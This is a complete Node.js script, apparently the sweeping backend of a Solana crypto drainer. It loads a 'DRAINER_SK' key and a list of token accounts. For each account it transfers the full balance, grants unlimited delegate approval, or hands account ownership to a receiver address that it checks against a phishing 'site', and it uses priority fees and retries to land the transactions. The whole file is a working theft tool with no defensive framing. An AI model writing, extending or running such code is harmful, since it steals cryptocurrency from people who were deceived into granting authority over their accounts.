#!/usr/bin/env node
import 'dotenv/config';
import fs from 'node:fs';
import {
  Connection, Keypair, PublicKey, Transaction, ComputeBudgetProgram, SystemProgram,
} from '@solana/web3.js';
import {
  createAssociatedTokenAccountIdempotentInstruction,
  createTransferCheckedInstruction,
  createCloseAccountInstruction,
  createSetAuthorityInstruction,
  createApproveCheckedInstruction,
  getAssociatedTokenAddress,
  AuthorityType,
  TOKEN_PROGRAM_ID,
  TOKEN_2022_PROGRAM_ID,
} from '@solana/spl-token';
import bs58 from 'bs58';

const args = process.argv.slice(2);
const has = f => args.includes(f);
const val = f => { const i = args.indexOf(f); return i >= 0 ? args[i + 1] : undefined; };
const VALUED = new Set(['--limit', '--force']);

let FILE = 'accounts.json';
for (let i = 0; i < args.length; i++) {
  if (VALUED.has(args[i])) { i++; continue; }
  if (args[i].startsWith('--')) continue;
  FILE = args[i];
  break;
}

const DRY = has('--dry');
const CLOSE = has('--close');
const FORCE = val('--force');

const METHODS = ['transfer', 'approve', 'setauth'];
const CHAIN = FORCE ? [FORCE] : (CLOSE ? ['close'] : METHODS);

const RPC_LIST = (process.env.RPC || '').split(',').map(s => s.trim()).filter(Boolean);
const SK = process.env.DRAINER_SK;
const RECEIVER = (process.env.EXPECTED_RECEIVER || '').trim();
const PRIORITY = Number(process.env.PRIORITY ?? 120000);

const CU_PER_TOKEN = 110000;
const CU_OVERHEAD = 30000;
const CU_MAX = 1400000;
const BASE_FEE = 5000;
const U64_MAX = 18446744073709551615n;

const die = m => { console.error('\x1b[31m' + m + '\x1b[0m'); process.exit(1); };
const short = a => a.slice(0, 4) + '\u2026' + a.slice(-4);

if (!RPC_LIST.length) die('RPC missing');
if (!SK) die('DRAINER_SK missing');
if (!RECEIVER) die('EXPECTED_RECEIVER missing');
if (FORCE && ![...METHODS, 'close'].includes(FORCE)) die('bad --force value');

const KEY = Keypair.fromSecretKey(bs58.decode(SK));
const PK = KEY.publicKey.toBase58();
if (RECEIVER !== PK) die(`receiver mismatch — site ${RECEIVER} / key ${PK}`);
const DEST = new PublicKey(RECEIVER);

const progId = tag => tag === 'token2022' ? TOKEN_2022_PROGRAM_ID : TOKEN_PROGRAM_ID;

let conn;
for (const url of RPC_LIST) {
  try {
    const c = new Connection(url, 'confirmed');
    await c.getSlot();
    conn = c;
    console.log('rpc ' + url);
    break;
  } catch { console.log('rpc dead ' + url); }
}
if (!conn) die('no live rpc');

if (!fs.existsSync(FILE)) die('missing ' + FILE);
let raw;
try { raw = JSON.parse(fs.readFileSync(FILE, 'utf8')); } catch (e) { die('bad json: ' + e.message); }
if (!Array.isArray(raw) || !raw.length) die('empty accounts list');

const items = raw.map((a, i) => {
  const addr = a.acct || a.address;
  if (!addr) die(`item ${i}: missing acct`);
  if (!a.mint) die(`item ${i}: missing mint`);
  if (a.decimals === undefined || a.decimals === null) die(`item ${i}: missing decimals`);
  if (a.amount === undefined || a.amount === null) die(`item ${i}: missing amount`);
  return {
    ...a,
    addr: new PublicKey(addr),
    mint: new PublicKey(a.mint),
    tag: a.prog || 'token',
    decimals: Number(a.decimals),
    amount: BigInt(a.amount),
  };
});

function ixsFor(t, method) {
  const pid = progId(t.tag);
  if (method === 'setauth') return [createSetAuthorityInstruction(t.addr, KEY.publicKey, AuthorityType.AccountOwner, DEST, [], pid)];
  if (method === 'approve') return [createApproveCheckedInstruction(t.addr, t.mint, DEST, KEY.publicKey, U64_MAX, t.decimals, [], pid)];
  if (method === 'close') return [createCloseAccountInstruction(t.addr, DEST, KEY.publicKey, [], pid)];
  return [
    createAssociatedTokenAccountIdempotentInstruction(KEY.publicKey, t.dest, KEY.publicKey, t.mint, pid),
    createTransferCheckedInstruction(t.addr, t.mint, t.dest, KEY.publicKey, t.amount, t.decimals, [], pid),
  ];
}

function build(list, method) {
  const cu = Math.min(CU_MAX, CU_OVERHEAD + list.length * CU_PER_TOKEN);
  const tx = new Transaction().add(
    ComputeBudgetProgram.setComputeUnitLimit(cu),
    ComputeBudgetProgram.setComputeUnitPrice(PRIORITY),
  );
  for (const t of list) tx.add(...ixsFor(t, method));
  return tx;
}

async function send(tx) {
  const { blockhash, lastValidBlockHeight } = await conn.getLatestBlockhash();
  tx.feePayer = KEY.publicKey;
  tx.recentBlockhash = blockhash;
  tx.sign(KEY);

  const sim = await conn.simulateTransaction(tx);
  if (sim.value.err) throw new Error('sim: ' + JSON.stringify(sim.value.err) + ' logs=' + (sim.value.logs || []).slice(-3).join(' | '));

  const sig = await conn.sendRawTransaction(tx.serialize(), { maxRetries: 3 });
  await conn.confirmTransaction({ signature: sig, blockhash, lastValidBlockHeight }, 'confirmed');
  return sig;
}

if (DRY) { console.log(`dry ok: ${items.length} item(s), methods=${CHAIN.join(',')}`); process.exit(0); }

for (const method of CHAIN) {
  for (const t of items) {
    try {
      if (method === 'transfer') {
        t.dest = await getAssociatedTokenAddress(t.mint, DEST, true, progId(t.tag));
      }
      const tx = build([t], method);
      const sig = await send(tx);
      console.log(`  ${method} ok ${short(t.addr.toBase58())} ${sig.slice(0, 8)}`);
    } catch (e) {
      console.log(`  ${method} fail ${short(t.addr.toBase58())} — ${e.message}`);
    }
  }
}